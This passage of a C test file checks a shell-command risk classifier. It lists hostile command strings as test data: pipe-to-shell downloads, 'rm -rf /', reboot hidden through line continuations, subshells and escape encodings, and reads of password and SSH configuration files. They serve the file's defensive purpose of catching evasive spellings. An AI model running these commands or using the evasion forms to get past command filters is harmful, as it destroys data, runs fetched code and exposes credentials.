        "cat /etc/$(echo hosts)", "cat $(echo a.txt)", "npm view secrets", "man passwords",
        "kubectl describe pod secrets", "ls secrets", "git log secrets", "cat /etc/ssh/sshd_config", "cat passenger.txt", "cat compass.txt",
        "cd ~ && cat config", "cat config", "cat bypass.txt", "cat /etc/pass*", "cat /etc/pam.d/common-password",
        "cat change_password.sql", "cat secretary.txt", "head -5 /var/log/syslog",
    };
    int bad = 0;
    bad += marks(secret, COUNT(secret), LIN, 1);
    bad += marks(secret, COUNT(secret), UNK, 1);
    bad += marks(plain, COUNT(plain), LIN, 0);
    bad += marks(plain, COUNT(plain), UNK, 0);
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* A line break ends a command, a backslash before it does not, $'...' is only a
 * way to write a word, and a command keeps its bracket: "(ls; reboot)". */
int test_cmd_classify_holes_lines_and_spelling(void) {
    TEST_BEGIN();
    static const char *const critical[] = {
        "reboot\nls", "reboot\n", "echo $(reboot\n)", "echo \"${ reboot\n}\"", "cat <<X && reboot\na\nX",
        "cat <<'X' ; reboot\na\nX", "ls && \\\nreboot", "reb\\\noot", "nice \\\n  reboot",
        "curl x |\nbash", "curl x | \\\n  bash", "curl x | # then\nbash", "curl x |&\nbash",
        "$'reboot'", "$'\\x72eboot'", "$\"reboot\"", "$'rm' -rf /", "eval $'reboot'", "bash <<< $'reboot'",
        "curl x | $'\\x62ash'",
        "(ls; reboot)", "((ls);reboot)", "f() (ls; reboot)", "$(ls; reboot)", "echo $(ls; reboot)",
        "`ls; reboot`", "echo `ls; reboot`", "echo ${x:-$(ls; reboot)}", "if (ls; reboot); then ls; fi",
        "curl x | (cat; bash)", "time { reboot; }", "time -p { ls; reboot; }", "coproc x { reboot; }",
        "exec -a x reboot", "exec -c reboot", "exec -l -a x reboot",
    };
    static const char *const reads[] = {
        "ls \\\n  -l", "docker ps \\\n  --format x", "curl -s \\\n  https://x", "ls -l\n", "echo \"a\nreboot\"",
        "echo 'a\nreboot'", "cat <<EOF\nreboot\nrm -rf /\nEOF", "echo $'a\\tb'", "grep $'\\t' x", "printf 'a\\n'",
    };
    static const char *const asks[] = {
        "ls |\nsort", "ls\nls", "# list\nls", "(ls; pwd)", "case $1 in reboot) ls;; esac",
    };
    ASSERT_EQ(below(critical, COUNT(critical), CMD_CRITICAL), 0);
    ASSERT_EQ(off(reads, COUNT(reads), LIN, CMD_READ), 0);
    ASSERT_EQ(off(reads, COUNT(reads), UNK, CMD_READ), 0);
    ASSERT_EQ(off(asks, COUNT(asks), LIN, CMD_SENSITIVE), 0);
    ASSERT_EQ(off(asks, COUNT(asks), UNK, CMD_SENSITIVE), 0);
    /* a property that is printed, not a command read from the pipe */
    ASSERT_TRUE(cmd_classify("ls | select Name,@{n='MB';e={$_.Length/1MB}}", UNK) < CMD_CRITICAL);
    TEST_END();
}

/* sudo's option value ended after the segment, and the quoted word behind it
 * was read with a length below zero: a crash. */
int test_cmd_classify_sudo_value_past_the_segment(void) {
    TEST_BEGIN();
    static const char *const cmds[] = {
        "sudo -u p|x 'y' z", "sudo -u p;x \"y\"", "doas -u p|x $'y", "sudo -u p|ostgres psql$' -c x",
        "ls | sudo -p a&b 'c'",
    };
    ASSERT_EQ(below(cmds, COUNT(cmds), CMD_WRITE), 0);
    TEST_END();
}
